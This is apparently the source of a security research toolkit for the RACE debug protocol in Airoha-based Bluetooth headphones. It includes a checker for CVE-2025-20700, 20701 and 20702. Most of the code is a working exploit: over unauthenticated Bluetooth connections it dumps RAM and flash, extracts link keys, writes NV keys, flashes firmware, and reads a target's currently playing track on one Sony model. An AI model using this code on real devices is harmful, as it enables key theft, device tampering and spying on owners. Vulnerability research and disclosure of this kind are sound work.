import sys
import struct
import logging
import asyncio
import argparse
import xml.etree.ElementTree as ET

from dataclasses import dataclass
from enum import Enum, auto

from hexdump import hexdump

from bumble.colors import color

from librace.constants import RaceType
from librace.fota import FOTAUpdater
from librace.packets import (
    ANCOff,
    ANCOn,
    ATCommand,
    EnterBluetooth30DUT,
    EnterBluetooth40DTM,
    EnterANCMPMode,
    GetANCHybridCapability,
    GetLinkKey,
    GetLinkKeyResponse,
    GetSDKInfo,
    PowerOff,
    PowerOffResponse,
    RaceHeader,
    RacePacket,
    ReadANCGain,
    ReadNVKey,
    RFTestStandby,
    SetANCGain,
    WriteANCGainToNVKey,
    WriteNVKey,
    BuildVersion,
    GetEDRAddress,
    GetEDRAddressResponse,
)
from librace.transport import (
    GATTBumbleChecker,
    GATTBumbleTransport,
    RFCOMMBumbleChecker,
    RFCOMMTransport,
)
from librace.race import RACE
from librace.dumper import (
    RACEDumper,
    RACEFlashDumper,
    RACERAMDumper,
)
from librace.parttable import parse_partition_table


PACKET_COMMANDS = {
    "RACE_READ_SDK_VERSION": GetSDKInfo,
    "RACE_GET_BD_ADDRESS": GetEDRAddress,
    "RACE_GET_BUILD_VERSION": BuildVersion,
    "RACE_SYSTEM_PMUOFF_MODE": PowerOff,
    "RACE_NVKEY_READFULLKEY": ReadNVKey,
    "RACE_NVKEY_WRITEFULLKEY": WriteNVKey,
    "ANC_ON": ANCOn,
    "ANC_OFF": ANCOff,
    "ANC_SET_GAIN": SetANCGain,
    "ANC_READ_GAIN": ReadANCGain,
    "ANC_WRITE_GAIN": WriteANCGainToNVKey,
    "ANC_HYBRID_CAPABILITY": GetANCHybridCapability,
    "ANC_ENTER_MP_MODE": EnterANCMPMode,
    "RACE_AT_COMMAND": ATCommand,
    "BT_3_0_DUT": EnterBluetooth30DUT,
    "BT_4_0_DTM": EnterBluetooth40DTM,
}

PACKET_REQUIRED_ARGUMENTS = {
    "RACE_NVKEY_READFULLKEY": ("nv_id", "length"),
    "RACE_NVKEY_WRITEFULLKEY": ("nv_id", "nv_value"),
    "ANC_ON": ("filter_index", "anc_mode"),
    "ANC_SET_GAIN": ("gain_ff_l", "gain_fb_l", "gain_ff_r", "gain_fb_r"),
    "ANC_WRITE_GAIN": ("gain_ff_l", "gain_fb_l", "gain_ff_r", "gain_fb_r"),
    "RACE_AT_COMMAND": ("at_command",),
}


def _parse_hex_u16(value: str) -> int:
    parsed = int(value, 16)
    if not 0 <= parsed <= 0xFFFF:
        raise argparse.ArgumentTypeError("value must fit in an unsigned 16-bit field")
    return parsed


def _parse_gain_index(value: str) -> int:
    parsed = int(value, 0)
    if not -0x8000 <= parsed <= 0x7FFF:
        raise argparse.ArgumentTypeError("gain index must fit in a signed 16-bit field")
    return parsed


def parse_args():
    parser = argparse.ArgumentParser(description="RACE Toolkit")
    parser.add_argument(
        "-t",
        "--transport",
        choices=["gatt", "bleak", "rfcomm", "usb"],
        default="gatt",
        help="Transport method (default: gatt)",
    )
    parser.add_argument(
        "--target-address", help="Target device Bluetooth classic address to connect to"
    )
    parser.add_argument(
        "--le-names",
        default=None,
        nargs="+",
        help="List of names to scan for if no address is given",
    )
    parser.add_argument(
        "-c",
        "--controller",
        default="usb:0",
        help="Bumble Bluetooth Controller (Required for RFCOMM, default: usb:0)",
    )
    parser.add_argument(
        "-d",
        "--device",
        default=None,
        help="USB device for USBHID transport. Given as VID:PID pair. By default the transport enumerates all devices and lets you choose.",
    )
    parser.add_argument(
        "--outfile", help="Output file for commands with output (default is stdout)."
    )
    parser.add_argument("--debug", action="store_true", help="Enable debug logging.")
    parser.add_argument(
        "--send-delay",
        type=float,
        default=0.0,
        help="Introduces a send delay between RACE messages. Might be required for old SDK versions?",
    )
    parser.add_argument(
        "--authenticate",
        action="store_true",
        help="Try to authenticate/pair during connection. Required for devices with pairing issues fixed. Put device into pairing mode and connect with this parameter. Ideally, this only needs to be done once.",
    )

    subparsers = parser.add_subparsers(dest="command", required=True)

    subparsers.add_parser(
        "check",
        help="Check for RACE vulnerabilities (CVE-2025-20700, CVE-2025-20701, CVE-2025-20702).",
    )

    ram_parser = subparsers.add_parser("ram", help="Read RAM memory")
    ram_parser.add_argument(
        "--address",
        type=lambda x: int(x, 16),
        required=True,
        help="Target address (hex parsed to int)",
    )
    ram_parser.add_argument(
        "--size",
        type=lambda x: int(x, 16),
        required=True,
        help="Number of bytes to dump (must be a multiple of 4)",
    )

    flash_parser = subparsers.add_parser("flash", help="Dump Flash memory")
    flash_parser.add_argument(
        "--address",
        type=lambda x: int(x, 16),
        required=True,
        help="Start address (hex parsed to int, must be a multiple of 0x100)",
    )
    flash_parser.add_argument(
        "--size",
        type=lambda x: int(x, 16),
        required=True,
        help="Number of bytes to dump (must be a multiple of 0x100)",
    )

    subparsers.add_parser(
        "link-keys", help="RACE Get Link Key Command (Will not work on many devices)"
    )
    subparsers.add_parser("bdaddr", help="RACE Get Bluetooth Address Command")
    subparsers.add_parser("sdkinfo", help="RACE Get SDK Information Command")
    subparsers.add_parser("buildversion", help="RACE Build Version Command")

    subparsers.add_parser(
        "mediainfo",
        help="Dump Current Listening Media Info. This is a proof-of-concept. Only works on some FW versions of Sony WH-CH720N.",
    )

    raw_parser = subparsers.add_parser(
        "raw", help="Send simple RACE packet with specified ID"
    )
    raw_parser.add_argument(
        "--id",
        type=lambda x: int(x, 16),
        required=True,
        help="ID of RACE command to send",
    )

    packet_parser = subparsers.add_parser(
        "packet", help="Send a predefined RACE packet"
    )
    packet_parser.add_argument(
        "--id",
        choices=PACKET_COMMANDS,
        required=True,
        help="Predefined packet command",
    )
    packet_parser.add_argument(
        "--nv-id",
        type=_parse_hex_u16,
        help="NV key ID (hexadecimal)",
    )
    packet_parser.add_argument(
        "--length",
        type=_parse_hex_u16,
        help="Number of NV key bytes to read (hexadecimal)",
    )
    packet_parser.add_argument(
        "--nv-value",
        type=bytes.fromhex,
        help="NV key value to write, as space-separated hex bytes",
    )
    packet_parser.add_argument(
        "--at-command",
        help="Single ASCII AT command to send (CRLF is added automatically)",
    )
    packet_parser.add_argument(
        "--filter-index",
        type=lambda value: int(value, 0),
        choices=(*range(0x01, 0x05), *range(0x09, 0x0C)),
        help="ANC filter coefficient index (for example 0x01)",
    )
    packet_parser.add_argument(
        "--anc-mode",
        type=lambda value: int(value, 0),
        choices=(0x00, 0x01, 0x02, 0x04),
        help="ANC mode (0x00 hybrid, 0x01 FF, 0x02 FB, 0x04 AiroThru)",
    )
    packet_parser.add_argument(
        "--sync-mode",
        type=lambda value: int(value, 0),
        choices=(0x00, 0x01, 0x02),
        default=0,
        help="ANC sync mode (0, 1, or 2; default: 0)",
    )
    packet_parser.add_argument(
        "--gain-ff-l",
        type=_parse_gain_index,
        help="Left feed-forward ANC gain index (signed, in 0.01 dB units)",
    )
    packet_parser.add_argument(
        "--gain-fb-l",
        type=_parse_gain_index,
        help="Left feed-back ANC gain index (signed, in 0.01 dB units)",
    )
    packet_parser.add_argument(
        "--gain-ff-r",
        type=_parse_gain_index,
        help="Right feed-forward ANC gain index (signed, in 0.01 dB units)",
    )
    packet_parser.add_argument(
        "--gain-fb-r",
        type=_parse_gain_index,
        help="Right feed-back ANC gain index (signed, in 0.01 dB units)",
    )

    command_book_parser = subparsers.add_parser(
        "command-book", help="Inspect a RACE Command Book XML file"
    )
    command_book_subparsers = command_book_parser.add_subparsers(
        dest="command_book_action", required=True
    )
    command_book_list_parser = command_book_subparsers.add_parser(
        "list", help="List command names and their request IDs"
    )
    command_book_list_parser.add_argument(
        "--file", required=True, help="Path to command_dut.xml"
    )
    

    command_book_send_parser = command_book_subparsers.add_parser(
        "send",
        help="Build and send a command defined in a RACE Command Book XML file",
    )
    command_book_send_parser.add_argument(
        "--file",
        required=True,
        help="Path to command_dut.xml",
    )
    command_book_send_parser.add_argument(
        "--command",
        dest="command_name",
        required=True,
        help="XML command name, for example RACE_READ_SFR",
    )
    command_book_send_parser.add_argument(
        "--field",
        action="append",
        default=[],
        metavar="NAME=VALUE",
        help="Set a request field; may be specified multiple times",
    )



    subparsers.add_parser(
        "dump-partition", help="Interactively choose and dump a partition"
    )

    fota_parser = subparsers.add_parser("fota", help="FOTA update")
    fota_parser.add_argument("--fota-file", help="The FOTA file")
    fota_parser.add_argument(
        "--dont-reflash",
        action="store_true",
        default=False,
        help="Prevent FOTA partition from being erased and reflashed. This is mainly to retry the currently flashed FOTA update,",
    )
    fota_parser.add_argument(
        "--chunks-per-write",
        type=int,
        default=3,
        help="How many chunks should be written in one flash write. Experiments show 3 works best. Larger numbers might not be possible.",
    )

    args = parser.parse_args()
    if args.command == "packet":
        missing = [
            f"--{name.replace('_', '-')}"
            for name in PACKET_REQUIRED_ARGUMENTS.get(args.id, ())
            if getattr(args, name) is None
        ]
        if missing:
            parser.error(f"{args.id} requires {', '.join(missing)}")
    return args


def command_book_list(path: str) -> None:
    try:
        root = ET.parse(path).getroot()
    except (OSError, ET.ParseError) as exc:
        raise ValueError(f"Unable to read Command Book XML: {exc}") from exc

    if root.tag != "CommandBook":
        raise ValueError(f"Expected a CommandBook root element, got {root.tag!r}")

    print(f"{'COMMAND':<48}REQUEST ID")
    for command in root:
        request = command.find("RequestFormat")
        request_ids = (
            [
                f"{field.tag}={field.get('value', '<dynamic>')}"
                for field in request
                if field.tag in ("race_id", "packet_id")
            ]
            if request is not None
            else []
        )
        print(f"{command.tag:<48}{', '.join(request_ids) or '-'}")


def _load_command_book(path: str) -> ET.Element:
    try:
        root = ET.parse(path).getroot()
    except (OSError, ET.ParseError) as exc:
        raise ValueError(f"Unable to read Command Book XML: {exc}") from exc

    if root.tag != "CommandBook":
        raise ValueError(f"Expected a CommandBook root element, got {root.tag!r}")

    return root


def _parse_command_book_fields(field_args: list[str]) -> dict[str, str]:
    fields = {}

    for item in field_args:
        if "=" not in item:
            raise ValueError(
                f"Invalid field {item!r}; expected NAME=VALUE"
            )

        name, value = item.split("=", 1)
        name = name.strip()

        if not name:
            raise ValueError(f"Invalid field specification: {item!r}")

        if name in fields:
            raise ValueError(f"Field {name!r} was specified more than once")

        fields[name] = value.strip()

    return fields


def _parse_xml_integer(value: str) -> int:
    try:
        return int(value, 0)
    except ValueError:
        # Also accept decimal values with leading zeroes.
        return int(value, 10)


def _serialize_command_book_field(
    field: ET.Element,
    overrides: dict[str, str],
    endian: str,
) -> bytes:
    name = field.tag
    field_type = field.get("type")
    raw_value = overrides.pop(name, field.get("value"))

    if raw_value is None:
        raise ValueError(
            f"Missing value for field {name!r}; "
            f"specify it with --field {name}=VALUE"
        )

    if field_type == "uint8_array":
        try:
            # Array values are supplied as space-separated hexadecimal bytes.
            data = bytes.fromhex(raw_value)
        except ValueError as exc:
            raise ValueError(
                f"Invalid hexadecimal byte array for {name!r}: {raw_value!r}"
            ) from exc

        array_length = field.get("array_length", "*")
        if array_length != "*":
            expected_length = int(array_length)
            if len(data) != expected_length:
                raise ValueError(
                    f"Field {name!r} requires {expected_length} bytes, "
                    f"got {len(data)}"
                )

        return data

    formats = {
        "uint8": ("B", 8, False),
        "uint16": ("H", 16, False),
        "uint32": ("I", 32, False),
        "int16": ("h", 16, True),
        "int32": ("i", 32, True),
    }

    if field_type not in formats:
        raise ValueError(
            f"Unsupported XML field type {field_type!r} for {name!r}"
        )

    if raw_value.startswith("__"):
        raise ValueError(
            f"Unsupported XML special value {raw_value!r} for field {name!r}"
        )

    fmt, bits, signed = formats[field_type]
    value = _parse_xml_integer(raw_value)

    minimum = -(1 << (bits - 1)) if signed else 0
    maximum = (1 << (bits - 1)) - 1 if signed else (1 << bits) - 1

    if not minimum <= value <= maximum:
        raise ValueError(
            f"Value {value} does not fit in {field_type} field {name!r}"
        )

    prefix = "<" if endian == "LE" else ">"
    try:
        return struct.pack(prefix + fmt, value)
    except struct.error as exc:
        raise ValueError(f"Unable to serialize field {name!r}: {exc}") from exc


def _build_command_book_packet(
    command: ET.Element,
    field_args: list[str],
) -> tuple[RacePacket, bool]:
    request = command.find("RequestFormat")

    if request is None or len(request) == 0:
        raise ValueError(
            f"{command.tag} does not define a RequestFormat"
        )

    overrides = _parse_command_book_fields(field_args)

    # Resolve the header fields. Some XML entries use packet_chan/packet_type
    # instead of packet_type/race_type.
    values = {
        field.tag: field.get("value")
        for field in request
        if field.get("value") is not None
    }

    def header_value(name: str, fallback: str | None = None) -> int:
        raw = values.get(name)

        if raw is None and fallback is not None:
            raw = values.get(fallback)

        if raw is None:
            raise ValueError(
                f"{command.tag} is missing the RACE header field {name!r}"
            )

        return _parse_xml_integer(raw)

    if "packet_chan" in values:
        head = header_value("packet_chan")
        race_type = header_value("race_type", "packet_type")
    else:
        head = header_value("packet_type")
        race_type = header_value("race_type")

    command_id_field = "race_id" if "race_id" in values else "packet_id"
    command_id = header_value(command_id_field)

    # These fields are represented in RaceHeader, not in RacePacket.payload.
    header_fields = {
        "packet_chan",
        "packet_type",
        "race_type",
        "packet_len",
        "race_id",
        "packet_id",
    }

    endian = command.get("endian", "LE").upper()
    if endian not in ("LE", "BE"):
        raise ValueError(
            f"Unsupported byte order {endian!r} in {command.tag}"
        )

    payload = bytearray()

    for field in request:
        if field.tag in header_fields:
            # Header fields are supplied to RaceHeader below.
            continue

        payload.extend(
            _serialize_command_book_field(field, overrides, endian)
        )

    if overrides:
        unknown = ", ".join(sorted(overrides))
        raise ValueError(
            f"Unknown field(s) for {command.tag}: {unknown}"
        )

    header = RaceHeader(
        head=head,
        type_=race_type,
        id_=command_id,
    )

    packet = RacePacket(header, bytes(payload))

    response_format = command.find("ResponseFormat")
    has_response = (
        response_format is not None
        and len(response_format) > 0
        and race_type != 0x5C
    )

    return packet, has_response


async def command_book_send(
    r: RACE,
    path: str,
    command_name: str,
    field_args: list[str],
    outfile: str | None = None,
) -> None:
    root = _load_command_book(path)
    command = root.find(command_name)

    if command is None:
        raise ValueError(
            f"Command {command_name!r} was not found in {path}"
        )

    packet, has_response = _build_command_book_packet(
        command,
        field_args,
    )

    logging.info(
        "Sending Command Book command %s (ID: 0x%04X)",
        command_name,
        packet.header.id,
    )

    await r.setup()

    if not has_response:
        await r.send(packet)
        logging.info("Command sent; no response is defined in the XML.")
        return

    timeout_ms = command.get("timeout")

    try:
        if timeout_ms is not None:
            timeout_seconds = int(timeout_ms) / 1000.0
            response = await asyncio.wait_for(
                r.send_sync(packet),
                timeout=timeout_seconds,
            )
        else:
            response = await r.send_sync(packet)


    except asyncio.TimeoutError as exc:
        raise TimeoutError(
            f"Timed out waiting for {command_name} response"
        ) from exc

    logging.info("Received response for %s", command_name)

    if outfile:
        with open(outfile, "wb") as f:
            f.write(response)
    else:
        hexdump(response)

    decoded = decode_command_book_response(
        path,
        command_name,
        response,
    )

    for name, value in decoded.items():
        if isinstance(value, bytes):
            logging.info("  %-24s %s", name, value.hex(" "))
        else:
            logging.info("  %-24s %s", name, value)
            



def _decode_command_book_field(
    field: ET.Element,
    data: bytes,
    offset: int,
    endian: str,
) -> tuple[object, int]:
    """Decode one ResponseFormat field and return (value, new_offset)."""

    field_type = field.get("type")
    name = field.tag

    formats = {
        "uint8": "B",
        "uint16": "H",
        "uint32": "I",
        "int16": "h",
        "int32": "i",
    }

    if field_type in formats:
        fmt = endian + formats[field_type]
        size = struct.calcsize(fmt)

        if offset + size > len(data):
            raise ValueError(
                f"Response too short while decoding {name}: "
                f"need {size} bytes, have {len(data) - offset}"
            )

        value = struct.unpack_from(fmt, data, offset)[0]
        return value, offset + size

    if field_type == "uint8_array":
        array_length = field.get("array_length", "*")

        if array_length == "*":
            size = len(data) - offset
        else:
            size = int(array_length, 0)

        if offset + size > len(data):
            raise ValueError(
                f"Response too short while decoding {name}: "
                f"need {size} bytes, have {len(data) - offset}"
            )

        value = data[offset:offset + size]
        return value, offset + size

    raise ValueError(
        f"Unsupported ResponseFormat field type {field_type!r} "
        f"for field {name!r}"
    )


def decode_command_book_response(
    xml_path: str,
    command_name: str,
    response: bytes,
) -> dict:
    """
    Decode a response using the command's XML ResponseFormat.

    Returns a dictionary containing the decoded response fields.
    """

    try:
        root = ET.parse(xml_path).getroot()
    except (OSError, ET.ParseError) as exc:
        raise ValueError(f"Unable to read Command Book XML: {exc}") from exc

    command = root.find(command_name)
    if command is None:
        raise ValueError(f"Unknown command: {command_name}")

    response_format = command.find("ResponseFormat")
    if response_format is None:
        raise ValueError(
            f"{command_name} has no ResponseFormat"
        )

    fields = list(response_format)

    if not fields:
        raise ValueError(
            f"{command_name} does not define a response"
        )

    # XML can specify endian on the command, ResponseFormat,
    # or individual fields. Default to little-endian.
    command_endian = (
        response_format.get("endian")
        or command.get("endian")
        or "LE"
    ).upper()

    if command_endian not in ("LE", "BE"):
        raise ValueError(
            f"Unsupported endian setting: {command_endian}"
        )

    endian = "<" if command_endian == "LE" else ">"

    # Determine whether this is a normal RACE packet or a raw response.
    race_header_fields = {
        "packet_type",
        "packet_chan",
        "race_type",
        "packet_len",
        "race_id",
        "packet_id",
    }

    has_race_header = any(
        field.tag in race_header_fields for field in fields
    )

    decoded = {}
    offset = 0

    if has_race_header:
        if len(response) < RaceHeader.SIZE:
            raise ValueError("Response is too short for a RACE header")

        header = RaceHeader.unpack(response)

        if header.length < 2:
            raise ValueError(
                f"Invalid RACE response length: {header.length}"
            )

        expected_total = RaceHeader.SIZE + header.length-2

        if len(response) < expected_total:
            raise ValueError(
                f"Incomplete RACE response: expected {expected_total} "
                f"bytes, received {len(response)}"
            )

        if len(response) > expected_total:
            raise ValueError(
                f"Received {len(response) - expected_total} "
                "unexpected trailing bytes"
            )

        # The two-byte command ID is included in header.length.
        payload = response[RaceHeader.SIZE + 0:]
        payload = payload[:header.length - 2]

        header_values = {
            "packet_type": header.head,
            "packet_chan": header.head,
            "race_type": header.type,
            "packet_len": header.length,
            "race_id": header.id,
            "packet_id": header.id,
        }

        for field in fields:
            name = field.tag

            if name not in header_values:
                continue

            actual = header_values[name]
            expected = field.get("value")

            if expected is not None and expected not in (
                "__LEN_TO_END__",
                "__CALC_CRC32__",
            ):
                expected_value = int(expected, 0)

                if actual != expected_value:
                    raise ValueError(
                        f"Unexpected {name}: "
                        f"expected 0x{expected_value:X}, "
                        f"received 0x{actual:X}"
                    )

            decoded[name] = actual

        data = payload

    else:
        # Non-RACE response, e.g. BROM_HANDSHAKE.
        data = response

    for field in fields:
        name = field.tag

        if name in race_header_fields:
            continue

        field_endian = field.get("endian", command_endian).upper()
        if field_endian not in ("LE", "BE"):
            raise ValueError(
                f"Unsupported endian setting for {name}: {field_endian}"
            )

        field_prefix = "<" if field_endian == "LE" else ">"

        value, offset = _decode_command_book_field(
            field,
            data,
            offset,
            field_prefix,
        )

        decoded[name] = value

    if offset != len(data):
        decoded["_remaining"] = data[offset:]

    return decoded



def _build_packet(args: argparse.Namespace) -> RacePacket:
    command_id = args.id
    packet_class = PACKET_COMMANDS[command_id]

    if command_id == "RACE_NVKEY_READFULLKEY":
        return packet_class(args.nv_id, args.length)
    if command_id == "RACE_NVKEY_WRITEFULLKEY":
        return packet_class(args.nv_id, args.nv_value)
    if command_id == "RACE_AT_COMMAND":
        return packet_class(args.at_command)
    if command_id == "ANC_ON":
        return packet_class(args.filter_index, args.anc_mode, args.sync_mode)
    if command_id == "ANC_OFF":
        return packet_class(args.sync_mode)
    if command_id in ("ANC_SET_GAIN", "ANC_WRITE_GAIN"):
        return packet_class(
            args.gain_ff_l, args.gain_fb_l, args.gain_ff_r, args.gain_fb_r
        )
    return packet_class()


class VulnerabilityStatus(Enum):
    UNKNOWN = auto()
    FIXED = auto()
    VULNERABLE = auto()
    NOT_APPLICABLE = auto()


@dataclass
class Vulnerability:
    id: str
    description: str
    status: VulnerabilityStatus = VulnerabilityStatus.UNKNOWN


async def command_check(args: argparse.Namespace):
    vulnerabilities = [
        Vulnerability("CVE-2025-20700", "Missing GATT authentication"),
        Vulnerability("CVE-2025-20701", "Missing BR/EDR authentication"),
        Vulnerability("CVE-2025-20702_LE", "RACE Protocol via BLE"),
        Vulnerability("CVE-2025-20702_BR_EDR", "RACE Protocol via Bluetooth Classic"),
    ]

    logging.info(color("Starting device check.", "red"))
    logging.info(color("Step 1: Scanning Bluetooth Low Energy devices.", "cyan"))
    logging.info("Scanning for 5 seconds...")
    bdaddr = args.target_address

    le_checker = GATTBumbleChecker(args.controller, args.target_address)
    await le_checker.setup(None)
    scan_res = await le_checker.scan_devices()
    if scan_res:
        addr, dev_name = scan_res
        logging.info(
            f"Your device is {dev_name} ({addr}). Trying to identify RACE UUIDs via GATT."
        )
        if await le_checker.check_UUIDs(addr):
            v = next((v for v in vulnerabilities if v.id == "CVE-2025-20700"), None)
            v.status = VulnerabilityStatus.VULNERABLE

            logging.info(f"Initiating a proper BLE connection to {dev_name} on {addr}.")
            le_transport = GATTBumbleTransport(args.controller, addr, [], False)
            le_transport.connection = le_checker.connection
            le_transport.device = le_checker.device
            await le_transport.setup_gatt(None)
            r = RACE(le_transport, args.send_delay)
            logging.info("Trying to read flash via BLE.")
            d = RACEFlashDumper(r, 0x08000000, 0x1000)
            status = VulnerabilityStatus.FIXED
            try:
                await asyncio.wait_for(d.dump(), 10.0)
                status = VulnerabilityStatus.VULNERABLE
            except asyncio.TimeoutError:
                logging.warning(
                    "Timeout! Unable to dump flash within 10 seconds. Device might be fixed!"
                )
            except Exception as e:
                logging.warning(
                    f"Unable to dump flash. Device might be fixed! Error is {e}"
                )
            v = next((v for v in vulnerabilities if v.id == "CVE-2025-20702_LE"), None)
            v.status = status

            r = RACE(le_transport, args.send_delay)
            await r.setup()
            if not bdaddr:
                try:
                    logging.info(
                        "Trying to obtain the Bluetooth Classic address for next step."
                    )
                    await asyncio.wait_for(r.send_sync(GetEDRAddress()), 8.0)
                    bdaddr = GetEDRAddressResponse.unpack(r.sync_payload).bd_addr
                    bdaddr = ":".join(f"{byte:02X}" for byte in bdaddr)
                    logging.info(
                        color(f"Got Bluetooth Classic address {bdaddr}", "cyan")
                    )
                except asyncio.TimeoutError:
                    logging.warning(
                        "Timeout! Unable to retrieve Bluetooth Classic address within 8 seconds. The RACE command might be unavailable, which is expected for many devices."
                    )
                except Exception as e:
                    logging.warning(f"Error receiving BD addr: {e}.")

            await le_transport.close()
            await le_checker.close()
    else:
        logging.info(
            color(
                "The device does not seem to be available via BLE. It is probably not vulnerable to CVE-2025-20700! You could try again to be sure.",
                "cyan",
            )
        )
        v = next((v for v in vulnerabilities if v.id == "CVE-2025-20700"), None)
        v.status = VulnerabilityStatus.NOT_APPLICABLE
        v = next((v for v in vulnerabilities if v.id == "CVE-2025-20702_LE"), None)
        v.status = VulnerabilityStatus.NOT_APPLICABLE
        await le_checker.close()

    logging.info(color("Step 2: Checking Bluetooth Classic connection", "cyan"))
    if not bdaddr:
        logging.error(
            "Now I need a Bluetooth address. If you have it, please supply it now: "
        )
        bdaddr = input()
    classic_checker = RFCOMMBumbleChecker(args.controller, bdaddr, False)
    await classic_checker.setup()
    logging.info("Trying to find RACE SSP RFCOMM UUID.")

    check_classic = True
    try:
        uuid = await classic_checker.check_UUIDs()
    except Exception as e:
        logging.error(f"Unable to create a Bluetooth Classic connection. Error: {e}")
        logging.error("Skipping the rest of Bluetooth Classic checks!")
        check_classic = False

    if check_classic:
        logging.info(
            "Checking Bluetooth Classic Pairing Issue by initiating an HfP connection."
        )
        auth_check = await classic_checker.check_auth_vuln()
        if auth_check:
            logging.info("Connection was successful without pairing!")
            v = next((v for v in vulnerabilities if v.id == "CVE-2025-20701"), None)
            v.status = VulnerabilityStatus.VULNERABLE
        else:
            logging.info("Connection without pairing was not successful.")
            v = next((v for v in vulnerabilities if v.id == "CVE-2025-20701"), None)
            v.status = VulnerabilityStatus.FIXED

        if uuid:
            logging.info("Trying to connect to RFCOMM RACE interface.")
            await classic_checker.close()

            rfcomm = RFCOMMTransport(args.controller, bdaddr, False, uuid=uuid)

            try:
                r = RACE(rfcomm, args.send_delay)
                await r.setup()

                logging.info("Trying to read flash via Bluetooth Classic.")
                d = RACEFlashDumper(r, 0x08000000, 0x1000)
                status = VulnerabilityStatus.FIXED
                try:
                    await asyncio.wait_for(d.dump(), 10.0)
                    status = VulnerabilityStatus.VULNERABLE
                    v = next(
                        (v for v in vulnerabilities if v.id == "CVE-2025-20701"), None
                    )
                    v.status = status
                except asyncio.TimeoutError:
                    logging.warning(
                        "Timeout! Unable to dump flash within 10 seconds. Device might be fixed!"
                    )
                except Exception as e:
                    logging.warning(
                        f"Unable to dump flash. Device might be fixed! Error is {e}"
                    )
                v = next(
                    (v for v in vulnerabilities if v.id == "CVE-2025-20702_BR_EDR"),
                    None,
                )
                v.status = status
                await rfcomm.close()
            except asyncio.CancelledError as e:
                logging.warning(
                    f"Error connecting to device via RACE over RFCOMM ({e})."
                )
                v = next(
                    (v for v in vulnerabilities if v.id == "CVE-2025-20702_BR_EDR"),
                    None,
                )
                v.status = VulnerabilityStatus.FIXED

        else:
            logging.warning("The device might not expose RACE via Bluetooth Classic!")
            v = next(
                (v for v in vulnerabilities if v.id == "CVE-2025-20702_BR_EDR"), None
            )
            v.status = VulnerabilityStatus.FIXED

    logging.info("Vulnerability status summary:")
    for v in vulnerabilities:
        logging.info(f"  [{v.status.name:<10}] {v.id}: {v.description}")


async def command_ram(r: RACE, address: int, size: int, outfile: str, debug: bool):
    if size % 0x4 != 0:
        logging.error(
            "Error! Address needs to be a multiple of 0x4 to be page-aligned!"
        )
        sys.exit()

    dumper = RACERAMDumper(r, address, size, progress=not debug)
    if outfile:
        with open(outfile, "wb") as f:
            await dumper.dump(fd=f)
    else:
        outbuf = await dumper.dump()
        hexdump(outbuf)


async def command_flash(r: RACE, address: int, size: int, outfile: str, debug: bool):
    if size % 0x100 != 0 or address % 0x100 != 0:
        logging.error(
            "Error! Address and size need to be multiples of 0x100 to be page-aligned!"
        )
        sys.exit()

    dumper = RACEFlashDumper(r, address, size, progress=not debug)
    if outfile:
        with open(outfile, "wb") as f:
            await dumper.dump(fd=f)
    else:
        outbuf = await dumper.dump()
        hexdump(outbuf)


async def command_link_keys(r: RACE, outfile: str):
    logging.info("Sending get link key request")
    await r.setup()
    p = GetLinkKey()
    res = await r.send_sync(p)
    pkt = GetLinkKeyResponse.unpack(res)
    logging.info("Got link key response")

    if outfile:
        with open(outfile, "wb") as f:
            f.write(pkt.payload)
    else:
        logging.info(f"Found {pkt.num_of_devices} link keys:")
        for i, key in enumerate(pkt.link_keys):
            logging.info(f"{i}: {key.hex()}")


async def command_bdaddr(r: RACE, outfile: str):
    logging.info("Sending get Bluetooth address request")
    await r.setup()
    p = GetEDRAddress()
    res = await r.send_sync(p)
    addr_pkt = GetEDRAddressResponse.unpack(res)
    logging.info("Got Bluetooth address response")

    if outfile:
        with open(outfile, "wb") as f:
            f.write(res)
    else:
        formatted_address = ":".join(f"{byte:02X}" for byte in addr_pkt.bd_addr)
        logging.info(formatted_address)


async def command_raw(r: RACE, id: int, outfile: str):
    logging.info("Sending raw RACE command")
    await r.setup()
    race_header = RaceHeader(head=0x5, type_=RaceType.CMD_EXPECTS_RESPONSE, id_=id)
    p = RacePacket(race_header)
    res = await r.send_sync(p)

    logging.info("Got response")

    if outfile:
        with open(outfile, "wb") as f:
            f.write(res)
    else:
        hexdump(res)


async def command_packet(r: RACE, args: argparse.Namespace):
    command_id = args.id
    packet = _build_packet(args)
    logging.info(f"Sending {command_id} request")
    await r.setup()

    if command_id in ("BT_3_0_DUT", "BT_4_0_DTM"):
        await r.send(RFTestStandby())
        await r.send(packet)
        logging.info(
            "Sent RF-test standby and mode commands; no response is defined for these commands."
        )
        return

    if command_id == "RACE_AT_COMMAND":
        await r.send(packet)
        logging.info("Sent AT command; no response is defined for this command.")
        return

    response = await r.send_sync(packet)

    if command_id == "RACE_SYSTEM_PMUOFF_MODE":
        power_off_response = PowerOffResponse.unpack(response)
        if power_off_response.return_code == 0:
            logging.info("Power-off command succeeded")
        else:
            logging.warning(
                f"Power-off command failed with status {power_off_response.return_code:#04x}"
            )

    if args.outfile:
        with open(args.outfile, "wb") as f:
            f.write(response)
    else:
        hexdump(response)


async def command_sdkinfo(r: RACE, outfile: str):
    logging.info("Sending get SDK info request")
    await r.setup()
    p = GetSDKInfo()
    res = await r.send_sync(p)
    logging.info("Got SDK info response")

    if outfile:
        with open(outfile, "wb") as f:
            f.write(res)
    else:
        logging.info(res[7:].decode("utf8"))


async def _get_buildversion(r: RACE):
    await r.setup()
    p = BuildVersion()
    return await r.send_sync(p)


async def command_buildversion(r: RACE, outfile: str):
    logging.info("Sending get build version request")
    res = await _get_buildversion(r)
    logging.info("Got build version response")

    if outfile:
        with open(outfile, "wb") as f:
            f.write(res)
    else:
        logging.info(res[7:].decode("utf8"))


async def _read_media_attr(d: RACEDumper, addr: str):
    ptr = await d.dump(addr, 0x4)
    ptr = struct.unpack("<I", ptr)[0]
    return (await d.dump(ptr, 0x40)).decode("utf8")


async def command_mediainfo(r: RACE):
    logging.info(
        "Trying to dump current playing media info. Identifying model and firmware version first..."
    )
    bv = await _get_buildversion(r)
    bv = bv[7:].replace(b"\x00", b"").decode("ascii")
    logging.info(f"Got buildversion `{bv}`.")

    dumper = RACERAMDumper(r, 0, 0, progress=False)
    if (
        bv
        == "mt2822x_evkMT2822_SDK_Sony-ER69_mdr14_c42sp_12023/01/12 19:15:56 GMT +08:00"
    ):
        t = await _read_media_attr(dumper, 0x14238C9C)
        al = await _read_media_attr(dumper, 0x14238CA4)
        ar = await _read_media_attr(dumper, 0x14238C8C)
        gen = await _read_media_attr(dumper, 0x14238CA8)
        logging.info("Your target is currently listening to:")
        logging.info(f"\tTrack: {t}")
        logging.info(f"\tAlbum: {al}")
        logging.info(f"\tArtist: {ar}")
        logging.info(f"\tGenre: {gen}")
